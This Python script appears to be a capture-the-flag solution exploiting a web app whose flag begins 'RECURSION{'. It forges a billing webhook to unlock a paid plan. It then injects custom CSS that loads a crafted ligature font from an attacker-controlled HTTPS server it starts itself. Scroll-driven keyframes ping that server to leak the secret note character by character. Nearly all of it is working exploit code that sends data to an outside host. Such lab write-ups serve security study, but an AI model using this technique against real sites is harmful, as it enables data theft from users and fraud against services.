import io
import os
import ssl
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse

import requests
from fontTools import subset
from fontTools.otlLib.builder import LigatureSubstBuilder, MultipleSubstBuilder
from fontTools.ttLib import TTFont

BASE_URL = 'http://localhost:61007'
# ATTACKER_URL = 'https://0.tcp.ap.ngrok.io:18509'
ATTACKER_URL = 'https://host.docker.internal:8443'

KNOWN = 'RECURSION{'
ALPHABET = '0123456789abcdef}'

WIDE_UNITS = 65535
BUCKET_PX = 256
NK = len(ALPHABET) + 2
RANGE_PX = NK * BUCKET_PX

FONT_PATH = os.path.join(
    os.path.dirname(os.path.abspath(__file__)), 'fonts/DejaVuSans.ttf'
)

STATE = {'prefix': ''}
PINGS = []
LOCK = threading.Lock()


def build(prefix):
    font = TTFont(FONT_PATH)

    ss = subset.Subsetter(subset.Options())
    ss.populate(text=''.join(chr(c) for c in range(0x20, 0x7F)))
    ss.subset(font)
    cmap = font.getBestCmap()
    if cmap is None:
        return None

    lig = LigatureSubstBuilder(font=font, location=None)
    multi = MultipleSubstBuilder(font=font, location=None)
    for t, c in enumerate(ALPHABET):
        target = chr(ord('A') + t)
        lig.ligatures[tuple(cmap[ord(x)] for x in prefix + c)] = target
        multi.mapping[target] = ['Z'] * (t + 1)

    gsub = font['GSUB'].table
    gsub.LookupList.Lookup.append(lig.build())
    gsub.LookupList.Lookup.append(multi.build())
    for rec in gsub.FeatureList.FeatureRecord:
        if rec.FeatureTag == 'liga':
            rec.Feature.LookupListIndex.append(len(gsub.LookupList.Lookup) - 2)
            rec.Feature.LookupListIndex.append(len(gsub.LookupList.Lookup) - 1)

    font['hmtx']['Z'] = (WIDE_UNITS, font['hmtx']['Z'][1])
    font.flavor = 'woff'
    buf = io.BytesIO()
    font.save(buf)
    return buf.getvalue()


class AttackerHandler(BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'

    def do_GET(self):
        parts = urlparse(self.path).path.strip('/').split('/')
        if parts == ['font']:
            with LOCK:
                data = build(STATE['prefix'])

            self.send_response(200)
            self.send_header('Content-Type', 'font/woff')
            self.send_header('Content-Length', str(len(data)))
            self.send_header('Cache-Control', 'no-store')
            self.end_headers()
            self.wfile.write(data)
        elif len(parts) == 2 and parts[0] == 'hit':
            with LOCK:
                PINGS.append(int(parts[1]))

            self.send_response(204)
            self.send_header('Content-Length', '0')
            self.end_headers()
        else:
            self.send_response(404)
            self.send_header('Content-Length', '0')
            self.end_headers()


d = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'cert')
httpd = ThreadingHTTPServer(('0.0.0.0', 8443), AttackerHandler)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(os.path.join(d, 'cert.pem'), os.path.join(d, 'key.pem'))
httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
threading.Thread(target=httpd.serve_forever, daemon=True).start()


KEYFRAMES = '\n'.join(
    '  {:.4f}% {{ background-image: {}; }}'.format(
        k / NK * 100,
        'none' if k == 0 else 'url(%s/hit/%d)' % (ATTACKER_URL, k),  # noqa: UP031
    )
    for k in range(NK)
)

CSS = (
    """
@font-face {
  font-family: exfil;
  src: url(__ATTACKER_URL__/font);
  font-display: block;
}

.markdown-body pre {
  width: 260px !important;
  max-width: 260px !important;
}
.markdown-body pre code {
  font-family: exfil !important;
  font-size: 8px !important;
  font-variant-ligatures: contextual;
}

.markdown-body pre {
  animation-timeline: scroll(inline self);
  animation-name: exfil-ping;
  animation-duration: auto;
  animation-range: 0px __RANGE__px;
  animation-timing-function: step-end;
}

@keyframes exfil-ping {
__KEYFRAMES__
}

body {
  animation: none;
}
""".replace('__ATTACKER_URL__', ATTACKER_URL)
    .replace('__RANGE__', str(RANGE_PX))
    .replace('__KEYFRAMES__', KEYFRAMES)
)

SESSION = requests.Session()
SESSION.verify = False

USERNAME = f'attacker-{uuid.uuid4().hex[:8]}'
PASSWORD = uuid.uuid4().hex[:16]

SESSION.post(
    f'{BASE_URL}/register', json={'username': USERNAME, 'password': PASSWORD}
).raise_for_status()

SESSION.post(
    f'{BASE_URL}/billing/plan',
    json={
        'type': 'checkout.session.completed',
        'data': {
            'account': USERNAME,
            'plan': 'pro',
            'payment_status': 'paid',
        },
    },
).raise_for_status()

SESSION.patch(
    f'{BASE_URL}/theme',
    json={'accent': '#0f0f0f', 'gutter': '#161616', 'custom_css': CSS},
).raise_for_status()


def probe_char(prefix):
    for _ in range(3):
        with LOCK:
            STATE['prefix'] = prefix
            PINGS.clear()

        try:
            r = SESSION.post(f'{BASE_URL}/review', json={'noteId': '1'})
            r.raise_for_status()
            overflow = int(r.json().get('overflowBlocks') or 0)
        except Exception as exc:  # noqa: BLE001
            print(f'  Renderer failed ({exc}), retrying')
            time.sleep(1.0)
            continue

        time.sleep(0.2)
        with LOCK:
            pings = sorted(set(PINGS))

        if overflow >= 1:
            index = max(pings) if pings else 0
            if 0 <= index < len(ALPHABET):
                return index

            print(f'  Bad ping bucket {pings}, retrying')

        time.sleep(1.0)

    raise RuntimeError(f'No usable render for prefix {prefix!r}')


prefix = KNOWN
while not prefix.endswith('}'):
    index = probe_char(prefix)
    prefix += ALPHABET[index]
    print(f'Char {ALPHABET[index]!r} -> prefix {prefix!r}')

print(f'Flag: {prefix}')
